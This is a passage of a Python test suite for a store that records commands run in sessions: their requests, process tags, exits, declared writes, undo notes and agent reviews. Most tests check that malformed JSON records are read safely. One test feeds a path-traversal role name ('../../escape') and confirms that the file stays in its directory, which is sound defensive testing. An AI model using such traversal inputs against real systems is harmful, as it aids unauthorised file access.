    ended = dataclasses.replace(ASKED, run=RUN, end=End(Exited(0), at=1610.0))
    _record_all(ended, tmp_path)
    _written(cf.write_started(SID, CID, STARTED, tmp_path))
    said = cf.write_released(SID, CID, Released(at=1.0, alive=1), "x", tmp_path)
    assert isinstance(said, Unwritten) and "end.json" in said.reason
    assert not (_dir(tmp_path) / cf.RELEASED_NAME).exists()


@pytest.mark.parametrize(
    "spoiled",
    [
        "{ not json",
        '{"format": 1, "id": "cmd-20261013T101500Z-0000000000ff", "at": 1.0, "alive": 1}',
        '{"format": 1, "id": "%s", "at": 1.0, "alive": 0}',
        '{"format": 1, "id": "%s", "at": 1.0, "alive": true}',
        '{"format": 1, "id": "%s", "alive": 2}',
    ],
)
def test_a_release_record_that_cannot_be_read_is_read_as_absent(
    tmp_path: Path, spoiled: str
) -> None:
    """
    And the command reads as a plain run with no end, which is then looked
    for: the answer that cannot hide a process that is alive.
    """
    running = dataclasses.replace(ASKED, run=RUN)
    _written(cf.write_request(ASKED, tmp_path))
    _written(cf.write_run(running, tmp_path))
    (_dir(tmp_path) / cf.RELEASED_NAME).write_text(spoiled % CID if "%s" in spoiled else spoiled)
    assert cf.read_released(SID, CID, tmp_path) is None
    assert cf.read_command(SID, CID, tmp_path) == dataclasses.replace(
        running, end=End(EndUnknown(), at=RUN.started_at)
    )
    assert cf.read_released("no-such-session", CID, tmp_path) is None


# -- the tag a command's processes carry, and what was seen outside its session ----


def test_the_tag_and_what_left_the_session_round_trip(tmp_path: Path) -> None:
    running = dataclasses.replace(ASKED, run=RUN)
    _record_all(running, tmp_path)
    tagged = dataclasses.replace(STARTED, tag="0f" * 32, cgroup="0::/user.slice/a.scope")
    _written(cf.write_started(SID, CID, tagged, tmp_path))
    held = json.loads((_dir(tmp_path) / cf.STARTED_NAME).read_text())
    assert (held["tag"], held["cgroup"]) == (tagged.tag, tagged.cgroup)
    assert cf.read_started(SID, CID, tmp_path) == tagged

    beside = End(Exited(0), at=1020.0, duration_s=1.0, escaped=(), unreadable=(4401, 4402))
    root = tmp_path / "beside"
    _record_all(dataclasses.replace(running, end=beside), root)
    assert json.loads((_dir(root) / cf.END_NAME).read_text())["unreadable"] == [4401, 4402]
    assert _command(cf.read_command(SID, CID, root)).end == beside

    for escaped in ((), (4301, 4302), None):
        root = tmp_path / f"end-{escaped}"
        end = End(Exited(0), at=1020.0, duration_s=1.0, escaped=escaped)
        command = dataclasses.replace(running, end=end)
        _record_all(command, root)
        held = json.loads((_dir(root) / cf.END_NAME).read_text())["escaped"]
        assert held == (None if escaped is None else list(escaped))
        assert _command(cf.read_command(SID, CID, root)).end == end


def test_records_written_before_there_was_a_tag_read_as_having_none(tmp_path: Path) -> None:
    """
    A command started by a build that set no tag has processes that carry
    none. Read as tagged, every one of them would be "not this command's".
    """
    running = dataclasses.replace(ASKED, run=RUN)
    _record_all(running, tmp_path)
    _written(cf.write_started(SID, CID, STARTED, tmp_path))
    path = _dir(tmp_path) / cf.STARTED_NAME
    obj = json.loads(path.read_text())
    assert obj.pop("tag") is None
    path.unlink()
    _put(path, obj)
    assert cf.read_started(SID, CID, tmp_path) == STARTED and STARTED.tag is None
    # A tag that is not text makes the file one this build cannot read.
    for wrong in (7, ["0f" * 32]):
        path.unlink()
        _put(path, {**obj, "tag": wrong})
        assert cf.read_started(SID, CID, tmp_path) is None, wrong
    # Text that is not a digest is no tag, and the rest of the record stands:
    # the entry a build before this one wrote there is known to whoever can
    # list the directory, so a process that carries it is not known to be the
    # command's. The command is then found by its shell's session, as one
    # with no tag is, and not lost by its record being thrown away.
    for not_a_digest in ("", f"PPTMSTR_COMMAND={CID}", "0f" * 31, "0F" * 32, "0f" * 32 + "\n"):
        path.unlink()
        _put(path, {**obj, "tag": not_a_digest})
        assert cf.read_started(SID, CID, tmp_path) == STARTED, not_a_digest
    # Nor is a group this build would not have written one to tie anything by.
    for wrong_group in ("", "x" * 4097):
        path.unlink()
        _put(path, {**obj, "tag": "0f" * 32, "cgroup": wrong_group})
        assert cf.read_started(SID, CID, tmp_path) == dataclasses.replace(STARTED, tag="0f" * 32)
    path.unlink()
    _put(path, {**obj, "tag": "0f" * 32})
    assert cf.read_started(SID, CID, tmp_path) == dataclasses.replace(STARTED, tag="0f" * 32)

    root = tmp_path / "end"
    command = dataclasses.replace(
        running, end=End(Exited(0), at=1020.0, duration_s=1.0, escaped=(4301,))
    )
    _record_all(command, root)
    path = _dir(root) / cf.END_NAME
    obj = json.loads(path.read_text())
    assert obj.pop("escaped") == [4301]
    path.unlink()
    _put(path, obj)
    read = _command(cf.read_command(SID, CID, root))
    assert read.end is not None and read.end.escaped is None
    for not_pids in (3, "4301", [4301, "x"], [True], [1], {"pid": 4301}):
        path.unlink()
        _put(path, {**obj, "escaped": not_pids})
        assert isinstance(cf.read_command(SID, CID, root), Unreadable), not_pids


# -- what the command writes, and how to undo it ----------------------------------


def _rewritten_request(root: Path, **keys: Any) -> None:
    """Set keys of ``request.json`` as something other than this build might have."""
    path = _dir(root) / cf.REQUEST_NAME
    obj = json.loads(path.read_text())
    obj.update(keys)
    path.unlink()
    path.write_text(json.dumps(obj))


@pytest.mark.parametrize(
    ("writes", "undo"),
    [
        (NOTHING, None),
        ((WriteTarget("staging", "users table, grants column"),), "restore from /b/x.sql"),
        (
            (WriteTarget("prod", "dns"), WriteTarget("github", "acme/api main")),
            "none: the push is public",
        ),
    ],
)
def test_writes_and_undo_are_read_back_as_written(
    tmp_path: Path, writes: Writes, undo: str | None
) -> None:
    command = dataclasses.replace(ENDED[0], writes=writes, undo=undo)
    _record_all(command, tmp_path)
    obj = json.loads((_dir(tmp_path) / cf.REQUEST_NAME).read_text())
    # Additive keys: the format a build before them reads is unchanged.
    assert obj["format"] == cf.FORMAT == 1
    assert obj[cf.WRITES_KEY] == (
        "nothing"
        if writes is NOTHING
        else [{"environment": w.environment, "target": w.target} for w in writes]
    )
    assert (cf.UNDO_KEY in obj) is (undo is not None)
    assert cf.read_command(SID, CID, tmp_path) == command


def test_a_request_from_before_writes_reads_as_not_stated_and_never_as_nothing(
    tmp_path: Path,
) -> None:
    """
    The property of the field: a request whose file has no ``writes`` -- every
    one filed before it existed -- reads as None, which is "not stated", and
    a command this build holds with no statement writes no key at all.
    """
    _record_all(ENDED[0], tmp_path)
    obj = json.loads((_dir(tmp_path) / cf.REQUEST_NAME).read_text())
    assert cf.WRITES_KEY not in obj and cf.UNDO_KEY not in obj
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.writes is None and read.writes is not NOTHING and read.undo is None
    # A null is the same as absent.
    _rewritten_request(tmp_path, writes=None, undo=None)
    assert _command(cf.read_command(SID, CID, tmp_path)).writes is None


@pytest.mark.parametrize(
    "spoiled",
    [
        {"writes": "Nothing"},
        {"writes": "none"},
        {"writes": []},
        {"writes": {"environment": "a", "target": "b"}},
        {"writes": [{"environment": "a"}]},
        {"writes": [{"environment": "a", "target": 3}]},
        {"writes": ["a"]},
        {"writes": [{"environment": "a\u0000", "target": "b"}]},
        {"undo": 3},
        {"undo": "a\u0000"},
    ],
)
def test_a_writes_or_undo_nothing_of_pptmstrs_wrote_marks_the_key_and_not_the_command(
    tmp_path: Path, spoiled: dict[str, Any]
) -> None:
    """
    The command is still read -- it may have run -- and the key reads as None
    beside a mark with the reason, which no reader takes for "not stated" or for
    ``NOTHING``. The other optional key is read as written.
    """
    command = dataclasses.replace(
        ENDED[0], writes=(WriteTarget("staging", "users"),), undo="restore /b/x.sql"
    )
    _record_all(command, tmp_path)
    _rewritten_request(tmp_path, **spoiled)
    read = _command(cf.read_command(SID, CID, tmp_path))
    [key] = spoiled
    other = "undo" if key == "writes" else "writes"
    assert getattr(read, key) is None
    why = read.unreadable_reason(key)
    assert why is not None and why.startswith(cf.REQUEST_NAME + ": "), why
    assert repr(key) in why
    assert getattr(read, other) == getattr(command, other)
    assert read.unreadable_reason(other) is None
    # Nothing else about the command changed.
    assert dataclasses.replace(read, unreadable=(), **{key: getattr(command, key)}) == command


def test_both_optional_keys_unreadable_are_both_marked(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    _rewritten_request(tmp_path, writes=7, undo=["x"])
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert [key for key, _ in read.unreadable] == ["writes", "undo"]
    assert read.writes is None and read.undo is None


@pytest.mark.parametrize("key", ["asked", "reason", "expects", "asked_at"])
def test_a_required_key_of_the_wrong_type_still_makes_the_request_unreadable(
    tmp_path: Path, key: str
) -> None:
    _record_all(ENDED[0], tmp_path)
    _rewritten_request(tmp_path, **{key: ["not", "this"]})
    read = cf.read_command(SID, CID, tmp_path)
    assert isinstance(read, Unreadable), read
    assert cf.REQUEST_NAME in read.reason


# -- reviews ------------------------------------------------------------------------


def _review(role: str = "reviewer", at: float = 1030.0, agent: str = "agent-9") -> Review:
    return Review(reviewer=(SID, agent), role=role, finding="it runs the Makefile", at=at)


def test_a_review_is_written_once_beside_the_request_and_read_back_with_the_command(
    tmp_path: Path,
) -> None:
    command = ENDED[0]
    _record_all(command, tmp_path)
    first = _review()
    assert cf.write_review(SID, CID, first, tmp_path) == Written(
        _dir(tmp_path) / "review-reviewer.json"
    )
    # Written once: a second under the name is refused and the first stands.
    assert isinstance(cf.write_review(SID, CID, _review(at=2000.0), tmp_path), Unwritten)
    lead = _review(role="lead", at=1020.0, agent=None)  # type: ignore[arg-type]
    _written(cf.write_review(SID, CID, lead, tmp_path))

    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.reviews == (lead, first)
    assert read == dataclasses.replace(command, reviews=(lead, first))


def test_another_agent_under_the_same_role_in_a_later_run_is_kept_beside_the_first(
    tmp_path: Path,
) -> None:
    """
    A role name is handed out again in a later run, so another agent can review
    the same command under it: its review takes the next numbered name and is
    read back after a restart beside the first, each naming its own reviewer.
    The first reviewer writing again is still refused.
    """
    _record_all(ENDED[0], tmp_path)
    first = _review(role="builder-2", agent="agent-1")
    later = _review(role="builder-2", at=5000.0, agent="agent-7")
    third = _review(role="builder-2", at=6000.0, agent="agent-8")
    assert _written(cf.write_review(SID, CID, first, tmp_path)).path.name == (
        "review-builder-2.json"
    )
    # A restart: nothing but the disk carries the first.
    assert _command(cf.read_command(SID, CID, tmp_path)).reviews == (first,)
    assert _written(cf.write_review(SID, CID, later, tmp_path)).path.name == (
        "review-builder-2.2.json"
    )
    assert _written(cf.write_review(SID, CID, third, tmp_path)).path.name == (
        "review-builder-2.3.json"
    )
    again = cf.write_review(SID, CID, dataclasses.replace(later, at=7000.0), tmp_path)
    assert again == Unwritten(cf.ALREADY_RECORDED)

    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.reviews == (first, later, third)
    for name, agent in (
        ("review-builder-2.json", "agent-1"),
        ("review-builder-2.2.json", "agent-7"),
        ("review-builder-2.3.json", "agent-8"),
    ):
        assert json.loads((_dir(tmp_path) / name).read_text())["reviewer"] == [SID, agent]


def test_a_review_name_taken_by_a_file_that_names_no_reviewer_is_passed_over(
    tmp_path: Path,
) -> None:
    """No review the store accepted is lost to a name a spoiled file holds."""
    _record_all(ENDED[0], tmp_path)
    (_dir(tmp_path) / "review-reviewer.json").write_text("not json")
    review = _review()
    assert _written(cf.write_review(SID, CID, review, tmp_path)).path.name == (
        "review-reviewer.2.json"
    )
    assert _command(cf.read_command(SID, CID, tmp_path)).reviews == (review,)


def test_every_numbered_review_name_taken_is_said(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    for n in range(1, cf._REVIEW_NAMES + 1):
        name = "review-reviewer.json" if n == 1 else f"review-reviewer.{n}.json"
        (_dir(tmp_path) / name).write_text("{}")
    refused = cf.write_review(SID, CID, _review(), tmp_path)
    assert isinstance(refused, Unwritten) and "is taken" in refused.reason


def test_a_review_with_no_request_is_refused(tmp_path: Path) -> None:
    assert isinstance(cf.write_review(SID, CID, _review(), tmp_path), Unwritten)


def test_a_role_that_is_not_a_plain_name_is_not_a_path(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    odd = _review(role="../../escape")
    written = _written(cf.write_review(SID, CID, odd, tmp_path))
    assert written.path.parent == _dir(tmp_path)
    assert written.path.name.startswith("review-agent-")
    assert _command(cf.read_command(SID, CID, tmp_path)).reviews == (odd,)


@pytest.mark.parametrize(
    "spoil",
    [
        lambda obj: obj.update(reviewer=["another-session", "a"]),
        lambda obj: obj.update(finding="a\u0000"),
        lambda obj: obj.pop("at"),
        lambda obj: obj.update(id="cmd-20261013T101500Z-ffffffffffff"),
    ],
)
def test_a_review_that_cannot_be_read_is_left_out_and_the_command_still_reads(
    tmp_path: Path, spoil: Any
) -> None:
    _record_all(ENDED[0], tmp_path)
    written = _written(cf.write_review(SID, CID, _review(), tmp_path))
    obj = json.loads(written.path.read_text())
    spoil(obj)
    written.path.unlink()
    written.path.write_text(json.dumps(obj))
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.reviews == () and read == ENDED[0]
